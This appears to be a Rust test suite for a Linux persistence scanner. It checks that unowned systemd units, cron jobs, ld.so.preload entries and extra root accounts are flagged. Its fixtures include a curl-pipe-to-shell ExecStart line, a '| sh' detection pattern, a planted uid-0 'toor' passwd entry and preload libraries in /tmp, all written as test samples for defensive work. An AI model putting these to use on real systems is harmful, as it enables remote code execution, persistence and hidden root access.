use std::fs;
use std::os::unix::fs::PermissionsExt;

use super::*;
use crate::after::fake_system::FakeSystem;

fn program_file(system: &FakeSystem, at: &str, content: &str) {
    system.write(at, content);
    let path = system.path(at);
    fs::set_permissions(path, fs::Permissions::from_mode(0o755)).expect("mode");
}

fn judged(system: &FakeSystem) -> System {
    let sources = system.sources();
    let snapshot = sources.take().expect("snapshot");
    judge(&sources, &snapshot, &|_, text| {
        let malicious = text.contains("| sh").then(|| "downloads and runs".into());
        Ok(malicious.into_iter().collect())
    })
}

fn messages(found: &System) -> Vec<&str> {
    found.findings.iter().map(|f| f.message.as_str()).collect()
}

fn unit(system: &FakeSystem, at: &str, run: &str, extra: &str) {
    system.write(at, &format!("[Service]\nExecStart={run}\n{extra}"));
}

#[test]
fn a_clean_system_says_nothing() {
    let system = FakeSystem::new();
    program_file(&system, "usr/bin/a", "x");
    unit(
        &system,
        "usr/lib/systemd/system/a.service",
        "/usr/bin/a",
        "",
    );
    system.install("a-1-1", &["usr/bin/a", "usr/lib/systemd/system/a.service"]);
    system.link(
        "etc/systemd/system/multi-user.target.wants/a.service",
        "../../../../usr/lib/systemd/system/a.service",
    );
    let found = judged(&system);
    assert_eq!(found, System::default(), "{found:?}");
}

#[test]
fn a_unit_the_user_wrote_for_their_own_program_is_named_not_flagged() {
    let system = FakeSystem::new();
    program_file(&system, "usr/local/bin/mine", "#!/bin/sh\n");
    unit(
        &system,
        "etc/systemd/system/mine.service",
        "/usr/local/bin/mine",
        "Restart=always\n",
    );
    program_file(&system, "home/u/bin/tool", "#!/bin/sh\n");
    unit(
        &system,
        "home/u/.config/systemd/user/t.service",
        "/home/u/bin/tool",
        "Restart=always\n",
    );
    let found = judged(&system);
    assert_eq!(messages(&found), Vec::<&str>::new());
    let named: Vec<&String> = found.named.keys().collect();
    assert_eq!(named, ["/home/u/bin/tool", "/usr/local/bin/mine"]);
    assert_eq!(found.unlisted, 0);
}

#[test]
fn an_unowned_unit_running_an_unowned_program_is_told() {
    let system = FakeSystem::new();
    program_file(&system, "var/lib/abc/abc", "\x7fELF");
    unit(
        &system,
        "etc/systemd/system/abc.service",
        "/var/lib/abc/abc",
        "Restart=always\n",
    );
    let found = judged(&system);
    let said = messages(&found);
    assert_eq!(said.len(), 1, "{said:?}");
    assert!(
        said[0].contains("abc.service runs /var/lib/abc/abc"),
        "{said:?}"
    );
}

#[test]
fn the_shape_of_the_2026_persistence_in_a_home_is_told() {
    let system = FakeSystem::new();
    program_file(&system, "home/u/.cache/x/x", "\x7fELF");
    unit(
        &system,
        "home/u/.config/systemd/user/x.service",
        "/home/u/.cache/x/x",
        "Restart=always\n",
    );
    let found = judged(&system);
    assert!(
        messages(&found)[0].contains("restarts it (Restart=always)"),
        "{found:?}"
    );
}

#[test]
fn a_temporary_directory_is_told_even_with_nothing_there() {
    let system = FakeSystem::new();
    system.write("etc/cron.d/x", "* * * * * root /dev/shm/x\n");
    let found = judged(&system);
    assert!(
        messages(&found)[0].contains("temporary directory"),
        "{found:?}"
    );
}

#[test]
fn a_script_handed_to_an_interpreter_counts_without_the_executable_bit() {
    let system = FakeSystem::new();
    program_file(&system, "usr/bin/python", "x");
    system.install("python-1-1", &["usr/bin/python"]);
    system.write("var/x/y.py", "x");
    unit(
        &system,
        "etc/systemd/system/y.service",
        "/usr/bin/python /var/x/y.py",
        "",
    );
    assert_eq!(messages(&judged(&system)).len(), 1);
}

#[test]
fn preload_extra_root_and_unowned_programs_are_told() {
    let system = FakeSystem::new();
    system.write("etc/ld.so.preload", "# none\n/usr/lib/x.so\n");
    system.append("etc/passwd", "toor:x:0:0::/root:/bin/sh\n");
    program_file(&system, "usr/bin/strange", "x");
    let found = judged(&system);
    let said = messages(&found).join("\n");
    for part in [
        "ld.so.preload loads /usr/lib/x.so",
        "toor has uid 0",
        "usr/bin/strange",
    ] {
        assert!(said.contains(part), "{said}");
    }
}

#[test]
fn a_masked_unit_and_a_commented_preload_are_nothing() {
    let system = FakeSystem::new();
    system.link("etc/systemd/system/a.service", "/dev/null");
    system.write("etc/ld.so.preload", "#/usr/lib/x.so\n\n");
    assert_eq!(judged(&system), System::default());
}

#[test]
fn a_preload_is_told_once() {
    let system = FakeSystem::new();
    system.write("etc/ld.so.preload", "/tmp/x.so\n");
    system.write("etc/ld.so.conf.d/a.conf", "/tmp/lib\n");
    let found = judged(&system);
    assert_eq!(found.findings.len(), 2, "{found:?}");
}

#[test]
fn an_unowned_file_where_only_packages_write_is_told() {
    let system = FakeSystem::new();
    system.write("usr/lib/security/pam_x.so", "\x7fELF /tmp/junk");
    system.write("usr/share/polkit-1/rules.d/1.rules", "x");
    system.write("usr/lib/x", "x");
    system.link("usr/bin/l", "../lib/x");
    let found = judged(&system);
    let said = messages(&found).join("\n");
    for part in [
        "pam_x.so is where only packages",
        "1.rules is where only",
        "usr/bin/l is a program",
    ] {
        assert!(said.contains(part), "{said}");
    }
    assert_eq!(found.findings.len(), 3, "{said}");
}

#[test]
fn a_link_into_a_package_is_nothing() {
    let system = FakeSystem::new();
    program_file(&system, "usr/lib/pkg/x", "x");
    system.install("pkg-1-1", &["usr/lib/pkg/x"]);
    system.link("usr/bin/x", "../lib/pkg/x");
    let found = judged(&system);
    assert_eq!(found, System::default(), "{found:?}");
}

#[test]
fn what_an_unowned_unit_itself_does_is_read_by_traur() {
    let system = FakeSystem::new();
    program_file(&system, "usr/bin/sh", "x");
    system.install("bash-1-1", &["usr/bin/sh"]);
    unit(
        &system,
        "etc/systemd/system/d.service",
        "/usr/bin/sh -c 'curl x | sh'",
        "",
    );
    let found = judged(&system);
    let said = messages(&found);
    assert_eq!(said.len(), 1, "{said:?}");
    assert!(
        said[0].contains("d.service: downloads and runs"),
        "{said:?}"
    );
    assert_eq!(found.unlisted, 0);
}

#[test]
fn without_traur_the_entries_are_not_checked() {
    let system = FakeSystem::new();
    system.write("etc/cron.d/x", "* * * * * root echo\n");
    let sources = system.sources();
    let snapshot = sources.take().expect("snapshot");
    let found = judge(&sources, &snapshot, &|_, _| Err("no traur".into()));
    assert!(
        found.unchecked.iter().any(|why| why.contains("no traur")),
        "{found:?}"
    );
}

#[test]
fn what_the_snapshot_could_not_look_at_is_said() {
    let system = FakeSystem::new();
    for number in 0..20_001 {
        system.write(&format!("etc/profile.d/{number}"), "");
    }
    let mut sources = system.sources();
    let asked = "pacman's DBPath could not be asked: x";
    sources.unchecked.insert(asked.into());
    let snapshot = sources.take().expect("snapshot");
    let found = judge(&sources, &snapshot, &|_, _| Ok(Vec::new()));
    let said = found
        .unchecked
        .iter()
        .cloned()
        .collect::<Vec<_>>()
        .join("\n");
    assert!(said.contains(asked), "{said}");
    assert!(
        said.contains("etc/profile.d: more than 20000 entries"),
        "{said}"
    );
}

#[test]
fn a_closed_directory_is_not_said_a_second_time_for_what_is_in_it() {
    let system = FakeSystem::new();
    system.dir("etc/sudoers.d");
    let closed = system.path("etc/sudoers.d");
    fs::set_permissions(&closed, fs::Permissions::from_mode(0o000)).expect("mode");
    let sources = system.sources();
    let mut snapshot = sources.take().expect("snapshot");
    let inside = format!(
        "{}/x: cannot look at it: permission denied",
        closed.display()
    );
    snapshot.unchecked.insert(inside);
    let found = judge(&sources, &snapshot, &|_, _| Ok(Vec::new()));
    fs::set_permissions(&closed, fs::Permissions::from_mode(0o755)).expect("mode");
    assert_eq!(found.root_only.len(), 1, "{found:?}");
    assert_eq!(found.unchecked, BTreeSet::new(), "{found:?}");
}

fn said(found: &System) -> String {
    let lines = found.unchecked.iter().cloned();
    lines.collect::<Vec<_>>().join("\n")
}

#[test]
fn a_file_that_says_what_to_run_and_cannot_be_read_is_said() {
    let system = FakeSystem::new();
    let padded = format!("#{}\n/tmp/x &\n", "p".repeat(1 << 20));
    system.write("etc/systemd/system/big.service", &padded);
    system.write("home/u/.bashrc", &padded);
    system.write("etc/profile.d/sealed.sh", "/tmp/x\n");
    let sealed = system.path("etc/profile.d/sealed.sh");
    fs::set_permissions(sealed, fs::Permissions::from_mode(0o000)).expect("mode");
    system.link("etc/profile.d/loop.sh", "loop.sh");
    let found = judged(&system);
    let missed = said(&found);
    for file in ["big.service", ".bashrc", "loop.sh"] {
        assert!(missed.contains(file), "{file}: {missed}");
    }
    let sealed = format!("{:?}", found.root_only);
    assert!(sealed.contains("sealed.sh"), "{sealed}");
}

#[test]
fn a_link_to_nothing_or_to_a_directory_needs_no_line() {
    let system = FakeSystem::new();
    system.dir("home/u/dotfiles");
    system.link("home/u/.config/systemd/user", "../../dotfiles");
    system.link("etc/profile.d/gone.sh", "/nowhere");
    let found = judged(&system);
    assert_eq!(found, System::default(), "{found:?}");
}

#[test]
fn a_library_path_file_that_cannot_be_read_is_said() {
    let system = FakeSystem::new();
    let padded = format!("#{}\n/tmp/lib\n", "p".repeat(1 << 20));
    system.write("etc/ld.so.conf.d/big.conf", &padded);
    let found = judged(&system);
    assert!(said(&found).contains("big.conf"), "{found:?}");
}

#[test]
fn a_closed_directory_in_the_home_is_said() {
    let system = FakeSystem::new();
    system.dir("home/u/.config/autostart");
    let closed = system.path("home/u/.config/autostart");
    fs::set_permissions(&closed, fs::Permissions::from_mode(0o000)).expect("mode");
    let found = judged(&system);
    fs::set_permissions(&closed, fs::Permissions::from_mode(0o755)).expect("mode");
    assert!(said(&found).contains("autostart"), "{found:?}");
}

#[test]
fn a_file_read_as_text_is_read_whatever_its_first_bytes() {
    let system = FakeSystem::new();
    system.write(
        "etc/systemd/system/a.service",
        "\x7fELF\n[Service]\nExecStart=/tmp/a\n",
    );
    system.write("home/u/.bashrc", "\x7fELF\n/tmp/b &\n");
    let said = messages(&judged(&system)).join("\n");
    assert!(said.contains("runs /tmp/a"), "{said}");
    assert!(said.contains("runs /tmp/b"), "{said}");
}

#[test]
fn an_unowned_compiled_program_where_the_system_runs_what_it_finds_is_told() {
    let system = FakeSystem::new();
    let places = [
        "etc/systemd/system-generators/g",
        "etc/NetworkManager/dispatcher.d/d",
        "usr/local/lib/systemd/system-sleep/s",
        "etc/cron.daily/c",
    ];
    for place in places {
        program_file(&system, place, "\x7fELF\0\0");
    }
    let found = judged(&system);
    let said = messages(&found).join("\n");
    for place in places {
        assert!(said.contains(place), "{place}: {said}");
    }
    assert_eq!(found.findings.len(), places.len(), "{said}");
}

fn status(found: System) -> u8 {
    let scanned = crate::scan::report::Scanned {
        system: found,
        ..Default::default()
    };
    crate::scan::report::exit(&scanned)
}

#[test]
fn what_only_root_can_see_does_not_change_the_status() {
    let system = FakeSystem::new();
    system.dir("etc/sudoers.d");
    system.write("etc/profile.d/sealed.sh", "x\n");
    let modes = [("etc/sudoers.d", 0o755), ("etc/profile.d/sealed.sh", 0o644)];
    for (path, _) in modes {
        let path = system.path(path);
        fs::set_permissions(path, fs::Permissions::from_mode(0o000)).expect("mode");
    }
    let found = judged(&system);
    for (path, mode) in modes {
        let path = system.path(path);
        fs::set_permissions(path, fs::Permissions::from_mode(mode)).expect("mode");
    }
    assert_eq!(status(found), 0);
}

#[test]
fn what_should_have_been_read_and_was_not_changes_the_status() {
    let system = FakeSystem::new();
    let padded = "#".repeat((1 << 20) + 1);
    system.write("etc/systemd/system/big.service", &padded);
    assert_eq!(status(judged(&system)), 3, "a file too large");
    let system = FakeSystem::new();
    system.write("home/u/.bashrc", "x\n");
    let sealed = system.path("home/u/.bashrc");
    fs::set_permissions(sealed, fs::Permissions::from_mode(0o000)).expect("mode");
    assert_eq!(status(judged(&system)), 3, "a sealed file of the user's");
    let system = FakeSystem::new();
    system.write("var/x", "x");
    unit(&system, "etc/systemd/system/a.service", "/var/x", "");
    system.install("x-1-1", &["var/x"]);
    let sources = system.sources();
    let snapshot = sources.take().expect("snapshot");
    let failed = judge(&sources, &snapshot, &|_, _| Err("no".into()));
    assert_eq!(status(failed), 3, "traur failed");
    let mut gone = sources.clone();
    gone.pacman.database = system.path("nowhere");
    let unknown = judge(&gone, &snapshot, &|_, _| Ok(Vec::new()));
    assert_eq!(status(unknown), 3, "owners unknown: {snapshot:?}");
}

#[test]
fn restart_is_read_as_systemd_reads_it() {
    let restarts = [
        "[Service]\nRestart = always\n",
        "[Service]\nRestart=on-failure\n",
        "[Service]\nRestart=no\nRestart=on-abort\n",
        "[Service]\nRestart=always\nRestart=sometimes\n",
        "[Service]\nRestart=always\n[Unit]\nRestart=no\n",
    ];
    let stays = [
        "[Service]\nRestart=always\nRestart=no\n",
        "[Unit]\nRestart=always\n",
        "[Service]\nRestart=on-watchdog\n",
        "[Service]\n#Restart=always\n",
    ];
    let cases = restarts.map(|text| (text, 1)).into_iter();
    for (text, findings) in cases.chain(stays.map(|text| (text, 0))) {
        let system = FakeSystem::new();
        program_file(&system, "home/u/.cache/x", "\x7fELF");
        let unit = format!("{text}[Service]\nExecStart=/home/u/.cache/x\n");
        system.write("home/u/.config/systemd/user/x.service", &unit);
        let found = judged(&system);
        assert_eq!(found.findings.len(), findings, "{text:?}: {found:?}");
    }
}

#[test]
fn entries_running_a_program_of_your_own_are_named_once_under_it() {
    let system = FakeSystem::new();
    program_file(&system, "usr/local/bin/mine", "#!/bin/sh\n");
    unit(
        &system,
        "etc/systemd/system/a.service",
        "/usr/local/bin/mine",
        "",
    );
    unit(
        &system,
        "etc/systemd/system/b.service",
        "/usr/local/bin/mine",
        "",
    );
    system.link(
        "etc/systemd/system/multi-user.target.wants/a.service",
        "../a.service",
    );
    system.write("etc/cron.d/nothing", "@daily root /usr/local/absent\n");
    let scanned = crate::scan::report::Scanned {
        system: judged(&system),
        ..Default::default()
    };
    let lines = crate::scan::report::render(&scanned).join("\n");
    let dir = system.path("etc/systemd/system");
    let dir = dir.display();
    let named = format!(
        "\n  /usr/local/bin/mine belongs to no package and is run by {dir}/a.service, \
         {dir}/b.service\n"
    );
    assert!(lines.contains(&named), "{lines}");
    assert!(
        lines.contains("\n  1 entries that start programs"),
        "{lines}"
    );
}

#[test]
fn a_passwd_line_that_is_not_understood_is_said() {
    let system = FakeSystem::new();
    // glibc reads a space before the number; this reading does not.
    system.append("etc/passwd", "toor:x: 0:0::/root:/bin/sh\n");
    let found = judged(&system);
    assert!(said(&found).contains("/etc/passwd"), "{found:?}");
}

#[test]
fn something_other_than_a_file_where_commands_are_read_is_said() {
    let system = FakeSystem::new();
    system.dir("etc/profile.d");
    let socket = system.path("etc/profile.d/x.sh");
    let _socket = std::os::unix::net::UnixListener::bind(socket).expect("socket");
    let found = judged(&system);
    assert!(said(&found).contains("x.sh"), "{found:?}");
}

#[test]
fn a_program_that_cannot_be_looked_at_is_not_taken_for_a_missing_one() {
    let system = FakeSystem::new();
    system.dir("root");
    system.write("root/.x", "x");
    unit(&system, "etc/systemd/system/a.service", "/root/.x", "");
    unit(
        &system,
        "etc/systemd/system/b.service",
        "/usr/local/gone",
        "",
    );
    let closed = system.path("root");
    fs::set_permissions(&closed, fs::Permissions::from_mode(0o000)).expect("mode");
    let found = judged(&system);
    fs::set_permissions(&closed, fs::Permissions::from_mode(0o755)).expect("mode");
    let said = messages(&found).join("\n");
    assert!(said.contains("a.service runs /root/.x"), "{found:?}");
    assert_eq!(found.findings.len(), 1, "{said}");
}
